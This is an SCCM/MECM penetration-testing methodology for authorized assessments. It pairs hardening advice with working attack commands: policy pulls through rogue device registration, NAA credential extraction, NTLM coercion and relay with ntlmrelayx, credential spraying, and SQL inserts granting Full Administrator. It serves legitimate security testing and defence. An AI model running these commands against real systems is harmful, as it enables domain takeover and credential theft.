---
technology: "SCCM / MECM (Microsoft Configuration Manager)"
kind: bug-bounty-methodology
audience: ai-agent
family: windows
version: 1.1
last-refresh: 2026-12-03
provenance: "thin unit — first-class depth, upstream research heavy. Evidence: one relay chain (ntlmrelayx + SCCMPoliciesAttack/SCCMDPAttack against MP HTTP; ghostsurf noted as the packaged successor). Upstream: SpecterOps posts.specterops.io (Coercing NTLM Authentication from SCCM, Apr 2022; Relaying NTLM Authentication from SCCM Clients, Jun 2022; The Phantom Credentials of SCCM), Guidepoint Security (Automatic Client Push & AD System Discovery, 2024; Compromising Network Access Accounts), Truesec 'SCCM Tier Killer', Palo Alto Unit 42 SCCM parts 1-2, Microsoft Learn (security-and-privacy-for-clients, Enhanced HTTP, accounts). Commands reproduced from upstream docs; lab-safe values substituted. Verified 2026-11-12. Enriched 2026-12-03: deepened phases with expected outputs, decision points, and evidence standards; added security-model overview, insecure/secure config pairs, CVE quick table, DP content/PXE phase, hierarchy-takeover expansion, hardening-tells decision tree, coverage closeout, Misconfiguration Manager cross-reference, and references trail. Sources consulted: SpecterOps Misconfiguration Manager docs and blog posts (2022–2026 inc. WebClient relay, ConfigManBearPig 2.0, MP relay secrets), Synacktiv CVE-2024-43468 advisory and SCCMSecrets SSTIC 2025, XM Cyber CVE-2026-47301 chain analysis, Palo Alto Unit 42 parts 1–2, WithSecure CMLoot, Microsoft Learn ConfigMgr security docs, NVD/MSRC advisories."
---

Companion pages: [[sccm|SCCM / MECM overview]] — the human introduction. Tool notes live in the separate tools vault (Vaults/tools). The [[mssql]] unit covers site-database testing; [[wsus]] often co-hosts on the same server.

---

# SCCM / MECM Penetration Testing Methodology

**A field guide for authorized assessments — v1.1 (2026-12-03)**

**In scope:** Microsoft Configuration Manager site infrastructure — site servers, management points (MP), distribution points (DP), the site database (`CM_<SITECODE>`), PXE-enabled DPs, and domain-joined SCCM clients — plus the AD objects, accounts, and protocols that connect them (client push installation accounts, the Network Access Account, NTLM relay paths, the AdminService REST API).

**Out of scope:** Intune-only (cloud-managed) endpoints with no on-prem ConfigMgr hierarchy. Co-managed endpoints are in scope on the ConfigMgr side. Nothing here applies to JAMF, Puppet, Chef, Ansible, or any other configuration-management product.

**Audience:** penetration testers and red teamers operating under an authorized engagement. Everything here assumes you have written permission, you respect the rules of engagement, and you avoid destructive or high-volume actions. SCCM-specific discipline: **never modify policies, deployments, or application packages** — a single bad deployment pushes to every managed host in the collection. Device registration creates AD objects (machine accounts) that must be cleaned up. Relay attacks are single-session; do not relay at scale. Evidence-oriented: one registration, one policy pull, one relay proves the finding.

---

## 1. The SCCM security model in one page

Configuration Manager is an endpoint-management platform whose job is to push software and policy to every Windows machine in the estate. Its security model is a set of trust boundaries that are off by default or routinely misconfigured, and that is where the findings live:

- **The MP deliberately distributes credentials.** The Network Access Account (NAA) username and password travel inside the machine policy every client downloads, DPAPI-protected with the system key — not a user password. Any local admin on any client, or any user who can read `OBJECTS.DATA` (world-readable DACL), recovers a domain credential that is over-privileged far too often.
- **The server initiates authentication to hosts you control.** Discovery records and automatic client push cause the site server to reach out and authenticate — with a client-push installation account that is usually local admin everywhere, or its own machine account. Combined with NTLM fallback, this inverts: the management point authenticates *to you*.
- **HTTP is the default transport; PKI/Enhanced HTTP are opt-in.** Where "HTTPS only" and "Require PKI client certificate" are off, the MP's policy endpoints accept NTLM over HTTP. Register a device with any machine account (default AD quota lets one user create 10) and pull the site's secret policies.
- **Site administration is rows in a SQL database.** SCCM's permission model (RBAC) lives in the `CM_<SITECODE>` database. An account with `sysadmin` on that instance promotes itself to Full Administrator by editing table entries — no console access needed.
- **There is no security boundary between sites in the same hierarchy.** Compromise of one primary site can extend to every site in the hierarchy via replication abuse, passive-site promotion, or AdminService relay.

The single most productive sentence in this methodology: **the management point will hand you credentials if you ask nicely, and the accounts it hands you are almost never least-privileged.**

### Where the money is (triage priority)

| Priority | Class | Typical SCCM shape | Typical severity |
|---|---|---|---|
| 1 | NAA credential theft (CRED-2/3/4) | Policy pull via rogue device, WMI on a client, OBJECTS.DATA on disk; phantom NAAs persist after decommission | High–Critical |
| 2 | Client push coercion + relay (ELEVATE-2) | Automatic push + NTLM fallback; installation/machine account authenticates to attacker SMB/HTTP; relay to MP, LDAP, or AD | High–Critical |
| 3 | Hierarchy/site takeover (TAKEOVER) | Relay to AdminService or SMS Provider; passive-site promotion; CAS replication abuse; WebClient→LDAP relay | Critical |
| 4 | MP HTTP rogue device registration | MP over HTTP + no PKI → register device, pull all secret policies | High |
| 5 | Site database escalation | Over-privileged NAA or service account reaches SQL `CM_<SITECODE>` with sysadmin; RBAC rows → Full Administrator | Critical |
| 6 | AdminService exploit chain (CVE-2026-47301) | Broken authz + path traversal → DLL load → SYSTEM on primary site server; public PoC | High–Critical |
| 7 | Distribution point content looting (CRED-6) | CMLoot/SCCMSecrets on DP shares; credentials in packages, scripts, task sequence media | Medium–High |
| 8 | PXE boot media secrets (CRED-1) | PXE-enabled DP; extract media password or task sequence variables from boot image | Medium–High |
| 9 | Unauthenticated SQL injection (CVE-2024-43468) | MP_Location endpoint on unpatched ConfigMgr ≤ 2403; CVSS 9.8 | Critical |
| 10 | MDT/deployment share credentials | CustomSettings.ini, bootstrap.ini on deployment shares with cleartext service accounts | Medium |
| 11 | Spoofing / auth bypass (CVE-2022-37972) | MECM spoofing on older unpatched builds | Medium–High |

Phases 0–2 build your target map and extract credentials; Phases 3–4 are where site-level compromise happens; Phases 5–6 round out content and database paths. Work them in order on a fresh target.

---

## Phase 0 — Recon and fingerprinting

Goal: find the site server, management point, and site code; determine whether the MP speaks HTTP (the fork in every later phase). Every finding from Phase 1 onward depends on what you learn here.

### 0.1 AD-based discovery

From any domain user context, the **System Management container** (`CN=System Management,CN=System,DC=...`) holds the site server objects and their SPNs. SCCMHunter's `find` module does this plus fuzzy matching for "SCCM"/"MECM" names, and reports SMB-signing status and site/DP/WSUS roles for each hit:

```bash
python3 sccmhunter.py find -u user -p 'pw' -d lab.corp -dc-ip 198.51.100.10
# -> [+] Found SCCM site server: sccm01.lab.corp
# -> [+] Site Code: PS1
# -> [+] Management Point: sccm01.lab.corp (HTTP)
# -> [+] Distribution Point: sccm-dp01.lab.corp
# -> [+] SMB Signing: disabled on sccm01.lab.corp
# -> [+] WSUS role detected: sccm01.lab.corp:8530
```

Alternative when SCCMHunter is not available — raw LDAP:

```bash
ldapsearch -H ldap://198.51.100.10 -b "CN=System Management,CN=System,DC=lab,DC=corp" \
  -D "user@lab.corp" -W "(objectClass=mSSMSSite)" cn mSSMSSiteCode dNSHostName
# -> cn: SMS-Site-PS1
# -> mSSMSSiteCode: PS1
# -> dNSHostName: sccm01.lab.corp
```

Record: every MP FQDN, site code, DP FQDN, and whether SMB signing is disabled (relay prerequisite for SMB targets).

### 0.2 Port and service fingerprinting

The MP answers HTTP(S) with SCCM-specific paths; the site database listens on 1433; 8530/8531 hint at a co-hosted WSUS role:

```bash
nmap -sV -p 80,443,445,1433,8530,8531,10123 sccm01.lab.corp
# -> 80/tcp   open  http       Microsoft IIS httpd
# -> 443/tcp  open  ssl/http   Microsoft IIS httpd
# -> 445/tcp  open  microsoft-ds
# -> 1433/tcp open  ms-sql-s   Microsoft SQL Server
```

Confirm the MP identity by probing SCCM-specific endpoints:

```bash
curl -s -o /dev/null -w '%{http_code}' http://sccm01.lab.corp/ccm_system/request
# -> 200 or 401 (confirms MP role; 404 = not an MP)

curl -s -o /dev/null -w '%{http_code}' http://sccm01.lab.corp/sms_mp/.sms_aut?MPLIST
# -> 200 with XML listing management points and site code
```

A `200` on `/ccm_system/request` over HTTP is the strongest single signal — it confirms the MP role *and* that HTTP is accepted.

### 0.3 Managed-client shortcuts

On a managed client you already control:

```powershell
SharpSCCM.exe local siteinfo
# -> SMS Provider: sccm01.lab.corp
# -> Site Code: PS1
# -> Management Point: sccm01.lab.corp
```

Also check the registry for cached site configuration:

```powershell
reg query "HKLM\SOFTWARE\Microsoft\CCM" /v NetworkAccessUsername 2>nul
reg query "HKLM\SOFTWARE\Microsoft\SMS\Mobile Client" /v AssignedSiteCode
# -> AssignedSiteCode    REG_SZ    PS1
```

### 0.4 First 15 minutes checklist

```bash
# Is the MP reachable over plain HTTP?
curl -s -o /dev/null -w '%{http_code} HTTP\n' http://sccm01.lab.corp/ccm_system/request
curl -s -o /dev/null -w '%{http_code} HTTPS\n' https://sccm01.lab.corp/ccm_system/request

# Is the AdminService API exposed?
curl -sk -o /dev/null -w '%{http_code}' https://sccm01.lab.corp/AdminService/wmi/SMS_Site
# -> 401 = present (requires auth); 404 = not exposed; 200 = auth bypass finding

# DP accessible over HTTP?
curl -s -o /dev/null -w '%{http_code}' http://sccm-dp01.lab.corp/sms_dp_smspkg$/
```

**Evidence to capture:** MP FQDN, site code, HTTP vs HTTPS posture, AdminService reachability, DP FQDNs, SMB-signing status. This is your decision fork:

**Decision point:**

| MP answers HTTP | PKI required | Your path |
|---|---|---|
| Yes | No | Full HTTP attack family → Phase 1 (rogue device), Phase 3 (client push coercion), Phase 4 (relay) |
| Yes | Yes | PKI blocks rogue registration; pivot to Phase 2 (client-side NAA), Phase 5 (DP content), Phase 6 (database) |
| HTTPS only | Yes | Client-side and database paths only → Phase 2, Phase 5, Phase 6 |
| HTTPS only | No (Enhanced HTTP) | Enhanced HTTP uses self-signed certs; test whether the MP still accepts machine-auth HTTP on legacy endpoints; pivot to client-side |

---

## Phase 1 — MP HTTP: register, then pull policy

Goal: abuse the management point's HTTP endpoints to register a rogue device and pull secret policies — including NAA credentials.

**Preconditions:** MP answers over HTTP; PKI client certificates not required; you can create a machine account in AD (default quota: 10 per user).

Where client PKI is not required, the MP's policy endpoints accept machine-authenticated HTTP. Unapproved devices are denied *secret* policies — the bypass is to register a new device (a machine account you create; default AD quota lets one user create 10):

```text
1. register:   POST http://<MP>/ccm_system_windowsauth/request   (new device record)
2. all policy: POST http://<MP>/ccm_system/request               (CCM_POST, XML client data)
3. specific:   GET  http://<MP>/SMS_MP/.sms_pol/{GUID}           (one policy by GUID)
```

### 1.1 Packaged implementations

```bash
# SCCMHunter http module — registers a device, downloads + de-obfuscates policy:
python3 sccmhunter.py http -u user -p 'pw' -d lab.corp -dc-ip 198.51.100.10 -ldaps -auto
# -> [+] Registered device: SCCMHunter-XXXX
# -> [+] Requesting policies...
# -> [+] Found 47 policies
# -> [+] Downloading secret policies...
# -> [+] NetworkAccessUsername: LAB\svc_sccm_naa
# -> [+] NetworkAccessPassword: <decrypted>

# sccmsecrets.py (Synacktiv) — same idea, explicit MP and client name:
python3 SCCMSecrets.py policies --management-point http://sccm01.lab.corp --client-name yourhost
# -> [+] Registered as yourhost
# -> [+] Retrieved X policies
# -> [+] Found NAA credentials in policy {GUID}
```

### 1.2 What to hunt in the returned policies

Hunt the returned policies for `NetworkAccessUsername`/`NetworkAccessPassword` `<PolicySecret>` blobs → Phase 2 for decryption. But NAA is not the only prize:

- **Task sequence variables** — may contain domain-join credentials, service account passwords, or deployment keys embedded in `OSDJoinAccount`/`OSDJoinPassword` variables.
- **Collection variables** — per-collection secrets set by administrators, delivered to any device in the collection.
- **Certificate profiles and scripts** — PKCS/SCEP profiles or compliance scripts with embedded credentials.

### 1.3 Decision point: device approval

If the site requires device approval before releasing secret policies, your registration succeeds but you receive only non-secret policies (no NAA blobs). Signals: the policy list is short and contains no `<PolicySecret>` CDATA sections. In this case:

- Pivot to Phase 2 (client-side NAA extraction — the blobs are already on every managed client).
- Pivot to Phase 3 (client push coercion — does not require your device to be approved).
- Pivot to Phase 5 (DP content — anonymous or authenticated access to distribution shares).

### 1.4 Insecure vs secure configuration — MP communication

```text
# INSECURE — MP accepts HTTP, no PKI requirement
# Site Properties → Client Computer Communication:
#   ☑ "HTTPS or HTTP"
#   ☐ "Use PKI client certificate (client authentication) when available"
# Effect: any domain user registers a device and pulls secret policies over HTTP

# SECURE — HTTPS only with PKI enrollment (or Enhanced HTTP)
# Site Properties → Client Computer Communication:
#   ☑ "HTTPS only"
#   ☑ "Use PKI client certificate (client authentication) when available"
# -or-
#   ☑ "Use Configuration Manager-generated certificates for HTTP site systems" (Enhanced HTTP)
# Effect: rogue device registration blocked; MP refuses non-PKI/non-Enhanced clients
```

**Noise discipline:** register at most one or two devices. Each registration creates a machine account in AD and a device record in SCCM — both visible to defenders monitoring `ms-DS-MachineAccountQuota` usage and new device records. Clean up registrations after the engagement.

**Evidence to capture:** the policy XML containing `<PolicySecret>` CDATA blocks; decrypted NAA username and password; the HTTP response proving the MP accepted HTTP authentication; screenshot or log of the registration step.

---

## Phase 2 — NAA credentials, three ways

Goal: extract the Network Access Account credential from a managed client. The NAA is the single most common initial foothold in SCCM assessments.

### 2.1 WMI on a client (needs high integrity / local admin)

```powershell
Get-WmiObject -Namespace "root\ccm\policy\Machine\ActualConfig" -Class CCM_NetworkAccessAccount
# returns DPAPI blobs (PolicySecret CDATA) for username + password

SharpSCCM.exe local secrets -m wmi
# -> [+] NetworkAccessUsername: LAB\svc_sccm_naa
# -> [+] NetworkAccessPassword: P@ssw0rd123!
```

### 2.2 Disk / CIM repository (lowest privilege)

The blobs physically live in `C:\Windows\System32\wbem\Repository\OBJECTS.DATA`, whose DACL permits world-read — any user can `strings` it for `<PolicySecret` blobs; decrypt with the **system** DPAPI masterkey (machine key, not a user password):

```powershell
SharpSCCM.exe local secrets -m disk
# -> [+] Parsing OBJECTS.DATA...
# -> [+] Found 3 PolicySecret blobs (including 1 historical/phantom)
# -> [+] Current NAA: LAB\svc_sccm_naa : P@ssw0rd123!
# -> [+] Phantom NAA: LAB\svc_old_naa : OldPassword!   (decommissioned but still on disk)
```

The disk method surfaces decommissioned "phantom" NAAs — credentials from accounts the administrator removed from the site configuration but that persist in the CIM repository. These phantom NAAs may still be active in AD even though they were removed from SCCM. Test every one.

```bash
# from Linux, as admin over the wire:
python3 sccmhunter.py dpapi -u user -p 'pw' -d lab.corp -dc-ip 198.51.100.10 -both
# -> [+] Dumping WMI secrets...
# -> [+] Dumping OBJECTS.DATA secrets...
# -> [+] NAA: LAB\svc_sccm_naa : P@ssw0rd123!
```

Alternative Linux tooling: SharpDPAPI's SCCM command (via BOF or cross-compile), DPLoot, and SystemDPAPIdump all decrypt NAA blobs with system masterkeys from a remote or local context.

### 2.3 Policy pull (Phase 1 output)

Same blob shape as the WMI/disk methods; the `<PolicySecret>` CDATA section from the downloaded policy XML decrypts with the system key or is handled end-to-end by SCCMHunter's `http` module.

### 2.4 Privilege assessment of the extracted NAA

The NAA "should" only have read access to DP content. Engagements (Truesec, Palo Alto Unit 42) repeatedly find NAAs that are local admin on member servers, can modify privileged groups, or reach the site database. **Always assess the actual privilege of every extracted account:**

```bash
# Check group memberships
net user svc_sccm_naa /domain
# -> Local Group Memberships:
# -> Global Group Memberships: Domain Users, Server-Admins   <-- over-privileged

# Test SQL access to the site database
python3 mssqlclient.py 'lab.corp/svc_sccm_naa:P@ssw0rd123!@sccm01.lab.corp' -windows-auth
# SQL> SELECT name FROM sys.server_principals WHERE type IN ('S','U')
# If this succeeds with sysadmin: → Phase 6 (site database takeover)

# Test local admin on other hosts
crackmapexec smb 198.51.100.0/24 -u svc_sccm_naa -p 'P@ssw0rd123!' -d lab.corp --local-auth
```

### 2.5 Insecure vs secure configuration — NAA

```text
# INSECURE — NAA configured; every client and policy carries the credential
# Site Administration → Software Distribution → Network Access Account:
#   Account configured: LAB\svc_sccm_naa
# Effect: credential in every client's WMI and OBJECTS.DATA, decryptable with system DPAPI key

# SECURE — Enhanced HTTP with no NAA
# Site Properties → Client Computer Communication:
#   ☑ "Use Configuration Manager-generated certificates for HTTP site systems"
# Site Administration → Software Distribution → Network Access Account:
#   (no account configured)
# Effect: clients use token-based or PKI authentication; no shared credential to extract
```

Microsoft's current guidance: stop using NAAs, enable Enhanced HTTP or PKI, and disable the NAA account in AD. The hardening tell that kills this phase: no `CCM_NetworkAccessAccount` WMI class populated and no `<PolicySecret>` blobs in `OBJECTS.DATA`. But check for phantoms anyway — disk artifacts outlive the setting.

**Evidence to capture:** decrypted NAA username and password; the WMI query or OBJECTS.DATA extraction showing the blobs; privilege-assessment results (group memberships, SQL access, local admin spray results); phantom NAAs if found.

---

## Phase 3 — Client push: make the MP authenticate to you

Goal: abuse automatic client push installation to coerce NTLM authentication from a privileged SCCM account to a host you control, then relay or crack the hash.

**Preconditions** (SpecterOps, Apr 2022): automatic site-wide client push installation + automatic site assignment enabled, "Allow connection fallback to NTLM" checked, PKI certificates not required, MP can reach you on 445 (or HTTP on any port when WebClient is enabled on the server).

### 3.1 The SMB coercion path (ELEVATE-2)

Mechanics: register/request as in Phase 1 but advertise your host (NetBIOS / FQDN / IP) — the site attempts client push to *you*: the **client push installation account** (frequently a local-admin-everywhere account) or the MP's **machine account** authenticates over SMB → capture (crack the challenge) or relay.

```bash
# Set up responder or ntlmrelayx to capture/relay
ntlmrelayx.py -t smb://198.51.100.20 -smb2support
# In parallel, trigger client push via SharpSCCM or SCCMHunter registration
# -> [*] SMBD: Received connection from 198.51.100.10 (sccm01.lab.corp)
# -> [*] Authenticating against smb://198.51.100.20 as LAB/SCCM-PUSH$ SUCCEED
# -> [*] Service installed on 198.51.100.20
```

Guidepoint's variant rides **AD system discovery**: attacker-controlled DNS/computer records get *discovered*, automatic push follows — site takeover when the push account is privileged.

### 3.2 The WebClient / HTTP coercion path (2026, SpecterOps)

During automatic client push, the site server attempts to map WebDAV shares on clients. When WebClient is installed on the site server, this starts the WebClient service, enabling HTTP-based NTLM coercion. The coerced authentication — from the site server's machine account or the client push account — can then be relayed to LDAP (if LDAP signing is not enforced) to grant a controlled account Full Administrator:

```bash
# Preconditions: WebClient installed on site server, LDAP signing not required
# Relay the HTTP NTLM auth to LDAP → modify SCCM RBAC
ntlmrelayx.py -t ldap://198.51.100.5 --escalate-user youruser
# Trigger client push to your host (the WebClient path)
# -> [*] HTTP NTLM auth from SCCM01$ relayed to LDAP
# -> [*] Modified RBAC: youruser → Full Administrator on site PS1
```

This is documented as TAKEOVER-8 in the Misconfiguration Manager project.

### 3.3 Hardening tells that kill this phase

- **Kerberos-only client push:** Microsoft's client guidance allows requiring Kerberos mutual authentication for client push (no NTLM fallback). A push attempt that never arrives usually means exactly this.
- **Automatic client push disabled:** no push = no coercion via this path.
- **WebClient not installed on the site server:** blocks the HTTP/LDAP relay variant (site servers do not install WebClient by default, but it may be present in production).
- **LDAP signing and channel binding required:** blocks relay to LDAP even if coercion succeeds.

When these tells are present, pivot to Phase 2 (client-side NAA extraction), Phase 4 (relay from other coercion sources like PetitPotam/PrinterBug), or Phase 5 (DP content).

### 3.4 Insecure vs secure configuration — client push

```text
# INSECURE — automatic push with NTLM fallback
# Site Configuration → Client Installation Settings → Client Push Installation:
#   ☑ "Enable automatic site-wide client push installation"
#   ☑ "Allow connection fallback to NTLM"
#   Client push installation account: LAB\svc_push (local admin everywhere)

# SECURE — Kerberos-only, or push disabled
# Site Configuration → Client Installation Settings → Client Push Installation:
#   ☐ "Enable automatic site-wide client push installation"
#   -or-
#   ☐ "Allow connection fallback to NTLM"   (Kerberos mutual auth required)
#   Client push account: least-privileged, not local admin fleet-wide
```

**Evidence to capture:** captured NTLM challenge/response (NetNTLMv2 hash); the account name and domain from the authentication attempt; successful relay proof (session established, RBAC modified, or SMB access gained); the site's client push configuration if observable.

---

## Phase 4 — Relay into the MP/DP applications themselves

Goal: relay a coerced or captured NTLM session into SCCM's own HTTP applications to dump policies or control distribution points.

**Preconditions:** a coerced NTLM authentication (from Phase 3, PetitPotam, PrinterBug, or any other coercion primitive); the MP/DP accepts HTTP; SMB signing disabled on target (for SMB relay targets).

### 4.1 The observed relay chain

With a coerced or captured NTLM session (PetitPotam/PrinterBug-era coercion still being the trigger), relay **into SCCM's HTTP applications** — the observed chain, matching Impacket's SCCM attack modules:

```bash
# Impacket ntlmrelayx with SCCM attack classes (stock ntlmrelayx now carries them;
# the chain patched httpattack.py — SCCMPoliciesAttack + SCCMDPAttack — before
# upstream integration; "ghostsurf" packages the same flow):
ntlmrelayx.py -t http://sccm-mp.lab.corp --http-port 8888 \
  --no-smb-server --no-rdp-server --no-mssql-server --no-rpc-server \
  --keep-relaying -socks
# relayed identity lands as an authenticated HTTP session on the MP/DP:
#   SCCMPoliciesAttack -> dump policies (NAA inside)
#   SCCMDPAttack       -> distribution point abuse (content write = execution fleet-wide)
```

Expected output on successful relay:

```text
# -> [*] Relaying to http://sccm-mp.lab.corp
# -> [*] SCCM Policies Attack: dumping policies...
# -> [*] Found NetworkAccessAccount in policy {GUID}
# -> [*] NAA Username: LAB\svc_sccm_naa
# -> [*] NAA Password: P@ssw0rd123!
```

### 4.2 Client-side DDR triggers for scaled coercion

SpecterOps' companion post shows the reverse direction too: any *client* can be made to authenticate (its machine account, on DDR/heartbeat triggers) when auto-push is on — `SharpSCCM` triggers DDRs collection-side. But **scale is a scope constraint**: triggering DDRs across a large collection is high-volume and high-visibility. One or two targeted triggers prove the finding.

### 4.3 Relay to the AdminService

The AdminService REST API (`https://<MP>/AdminService/`) is a newer relay target. If the relayed identity has SCCM administrative privileges, the AdminService grants full site control — script deployment, collection management, application creation:

```bash
ntlmrelayx.py -t https://sccm01.lab.corp/AdminService/wmi/SMS_Admin \
  --http-port 8888 --no-smb-server
# -> [*] Relayed authentication to AdminService
# -> [*] Enumerating SMS_Admin objects...
```

This path is documented as TAKEOVER-5 in the Misconfiguration Manager project.

**Evidence to capture:** the relay session log showing successful authentication; dumped policies or AdminService responses; the coercion source (which account authenticated and from where).

---

## Phase 5 — Distribution point content and PXE

Goal: extract credentials and sensitive content from distribution point shares and PXE boot infrastructure.

### 5.1 DP content looting (CRED-6)

Distribution points serve packages, applications, and task sequence content via SMB (`\\DP\SMS_DP$`, `\\DP\SCCMContentLib$`) and/or HTTP. CMLoot inventories accessible content and bulk-downloads files:

```powershell
# CMLoot — inventory and download from a DP
Invoke-CMLootInventory -SCCMHost sccm-dp01.lab.corp -OutFile loot-inventory.txt
# -> Found 342 files across 47 packages
Invoke-CMLootDownload -InventoryFile loot-inventory.txt -OutFolder ./loot/
```

```bash
# SCCMSecrets — HTTP-based DP content extraction
python3 SCCMSecrets.py files --distribution-point http://sccm-dp01.lab.corp
```

What to hunt in downloaded content: scripts with hardcoded credentials, MSI packages with embedded service accounts (extract with `msiextract`), configuration files (`web.config`, `appsettings.json`), and task sequence references that point to additional credential stores.

### 5.2 PXE boot media secrets (CRED-1)

PXE-enabled distribution points serve boot images to network-booting clients. If PXE is enabled without a password, or with a weak password, an attacker on the same network segment can:

1. Request a PXE boot image from the DP.
2. Extract the media password (if set) from the boot media variables.
3. Extract task sequence variables — which may contain `OSDJoinAccount`/`OSDJoinPassword` (domain-join credentials), network share credentials, or administrative passwords.

Tooling: **PXEThief** (Christopher Panayi) and its Python port **pxethiefy** (SpecterOps) handle the extraction end-to-end. The prerequisite is network-level access to the PXE-enabled DP (UDP 67/68 for DHCP, TFTP for the boot image).

### 5.3 Task sequence credential extraction

Task sequences are SCCM's orchestration mechanism for OS deployment. They frequently embed:

- **Domain-join credentials** (`OSDJoinAccount` / `OSDJoinPassword`)
- **Run-as accounts** for "Run Command Line" and "Run PowerShell Script" steps
- **Network access credentials** for connecting to external shares during deployment

These credentials appear in task sequence policy XML (extractable via Phase 1 policy pull), in boot media (Phase 5.2), and in the site database (Phase 6). Christopher Panayi's research documents the extraction methods per storage location.

**Evidence to capture:** downloaded DP content with credentials; PXE boot media extraction output; task sequence variables containing credentials; the specific package IDs and content paths.

---

## Phase 6 — Site database and hierarchy takeover

Goal: escalate from any SCCM administrative foothold to full site control, and from one site to the entire hierarchy.

### 6.1 SQL on `CM_<SITECODE>`

SCCM administration is rows in this database; a service account or NAA with `sa`-level reach promotes itself to Full Administrator by editing table entries (Truesec's tier-killer cases):

```sql
-- Check current SCCM admins
SELECT AdminID, LogonName, Permissions FROM CM_PS1.dbo.RBAC_Admins;

-- Promote a controlled account to Full Administrator (DESTRUCTIVE — confirm scope)
INSERT INTO CM_PS1.dbo.RBAC_Admins (AdminSID, LogonName, IsGroup, Permissions, SourceSite)
VALUES (@YourSID, 'LAB\youruser', 0, 'Full Administrator', 'PS1');
```

**Gate:** confirm with your engagement lead before modifying RBAC rows. This is a state-changing action with site-wide impact. The read-only proof (showing you *can* access the database with sysadmin) is usually sufficient evidence.

Check the [[mssql]] unit methodology for reaching and using the site database — service-account enumeration, SQL login brute-force, and privilege-escalation paths from `db_owner` to `sysadmin`.

### 6.2 Hierarchy takeover paths

The Misconfiguration Manager project documents nine TAKEOVER techniques. The most field-relevant:

- **TAKEOVER-1:** Site takeover via SCCM's site-to-site replication mechanism — a compromised child primary site pushes malicious replication data to the CAS.
- **TAKEOVER-5:** Relay coerced NTLM to the AdminService on a remote SMS Provider — grants Full Administrator to the relayed identity.
- **TAKEOVER-7:** Promote a passive site server to active — if a passive site exists, an attacker who compromises it can trigger promotion.
- **TAKEOVER-8:** Relay to LDAP — coerced HTTP NTLM (from WebClient) relayed to a domain controller to modify the site's RBAC or AD permissions.

SpecterOps' 2023 hierarchy-takeover research established the foundational principle: **there is no security boundary between sites in the same hierarchy.** Control of one primary site's database or AdminService extends to every site in the hierarchy.

### 6.3 SMS Admins and persistence

Once Full Administrator, standard persistence is membership in **SMS Admins** + an application deployment (your own binary, fleet-wide) — the "malicious activity indistinguishable from admin work" property defenders cite. SMS Admins membership survives site rebuilds and is not visible in standard AD privilege audits.

**Gate:** application deployment to production collections is destructive and far exceeds assessment scope unless explicitly authorized. Document the *path* (SMS Admins membership + deployment capability) without executing it.

### 6.4 MDT integrations

**MDT integrations:** `CustomSettings.ini` and `bootstrap.ini` on deployment shares carry cleartext service credentials far too often — include `Packages$`-style shares in sweep patterns (Truesec case):

```bash
# Search deployment shares for credential files
smbclient //sccm01.lab.corp/DeploymentShare$ -U user -c 'get Control\CustomSettings.ini'
# -> [+] CustomSettings.ini contents:
# ->   UserID=LAB\svc_deploy
# ->   UserPassword=DeployP@ss!
# ->   UserDomain=LAB
```

**Evidence to capture:** SQL access proof (query results showing RBAC_Admins); the account and privilege level that reached the database; MDT credential files; hierarchy-takeover path documentation (which TAKEOVER technique applies and what preconditions are met).

---

## Phase 7 — Hardening tells and the decision tree

Goal: recognize the defensive posture quickly and pivot to the right attack path without wasting time on hardened surfaces.

### 7.1 Observable hardening signals

| Signal | How to detect | What it blocks |
|---|---|---|
| HTTPS-only on MP | Phase 0: HTTP probe returns connection refused or redirect to 443 | Phases 1, 4 (HTTP relay) |
| PKI client certificates required | Phase 1: registration returns cert-required error | Phase 1 (rogue device) |
| Enhanced HTTP enabled (no PKI) | Phase 1: MP accepts self-signed CM-generated certs but rejects bare NTLM | Phase 1 (rogue device — partial) |
| No NAA configured | Phase 2: WMI class empty, no PolicySecret in OBJECTS.DATA (but check for phantoms) | Phase 2 (NAA extraction — current) |
| Automatic client push disabled | Phase 3: no push attempt arrives after registration | Phase 3 (coercion) |
| Kerberos-only client push | Phase 3: push attempt uses Kerberos, NTLM relay fails | Phase 3 (NTLM relay) |
| SMB signing enforced | Phase 0: SCCMHunter reports signing enabled | Phase 4 (SMB relay targets) |
| LDAP signing + channel binding required | Phase 3.2: relay to LDAP fails | TAKEOVER-8 (LDAP relay) |
| WebClient not installed on site server | Phase 3.2: no HTTP coercion possible from push | TAKEOVER-8 (WebClient variant) |
| Site database least-privilege | Phase 6: NAA/service accounts cannot authenticate to SQL or lack sysadmin | Phase 6 (database takeover) |

### 7.2 The decision tree

```text
START → Phase 0 (find the site)
  │
  ├─ MP answers HTTP + no PKI required?
  │   ├─ YES → Phase 1 (rogue device + policy pull)
  │   │         ├─ NAA found? → Phase 2.4 (assess privilege)
  │   │         └─ No NAA? → Phase 5 (DP content), Phase 3 (coercion)
  │   └─ NO (HTTPS-only or PKI) → skip Phase 1
  │
  ├─ On a managed client with local admin?
  │   └─ YES → Phase 2 (WMI/disk NAA extraction)
  │             └─ NAA found? → Phase 2.4 (assess privilege) → Phase 6 if DB reachable
  │
  ├─ Automatic client push + NTLM fallback?
  │   └─ YES → Phase 3 (coercion) → Phase 4 (relay to MP/DP/LDAP)
  │
  ├─ DP accessible (SMB or HTTP)?
  │   └─ YES → Phase 5 (content looting, PXE)
  │
  └─ Database reachable with any extracted account?
      └─ YES → Phase 6 (site database → Full Administrator)
```

---

## 8. Reporting for assessments

Structure every finding the same way:

1. **Title — impact first.** "NAA credential `LAB\svc_sccm_naa` extractable from any managed client via OBJECTS.DATA (world-readable); account has sysadmin on site database" beats "SCCM credential found".
2. **Preconditions.** Domain user, local admin on one client, network position for relay — whatever the minimum is.
3. **Steps / PoC.** Copy-pasteable commands, one step per action, expected vs. actual output.
4. **Evidence.** Redacted credential values (show the account name, redact the password after proving extraction); relay session logs; SQL query results.
5. **Remediation.** SCCM-specific: cite the Misconfiguration Manager PREVENT technique (e.g., PREVENT-3 for NAA hardening, PREVENT-8 for PKI enforcement), and name the site-configuration setting the administrator needs to change.

Severity mapping for SCCM findings:

| Finding | Typical severity | Rationale |
|---|---|---|
| NAA extraction + over-privileged account | Critical | Domain credential with lateral-movement capability, extractable at scale |
| NAA extraction + least-privileged account | High | Domain credential, limited blast radius |
| Client push coercion → relay → site admin | Critical | Unauthenticated site takeover from domain user |
| Hierarchy takeover (any TAKEOVER path) | Critical | Full control of the management plane for the entire estate |
| Site database access with sysadmin | Critical | Full site admin via RBAC manipulation |
| DP content with embedded credentials | High | Credential theft from content accessible to managed clients |
| PXE boot media secrets | High | Domain-join credentials or deployment secrets |
| Phantom NAA (decommissioned but active in AD) | High | Historical credential still usable |
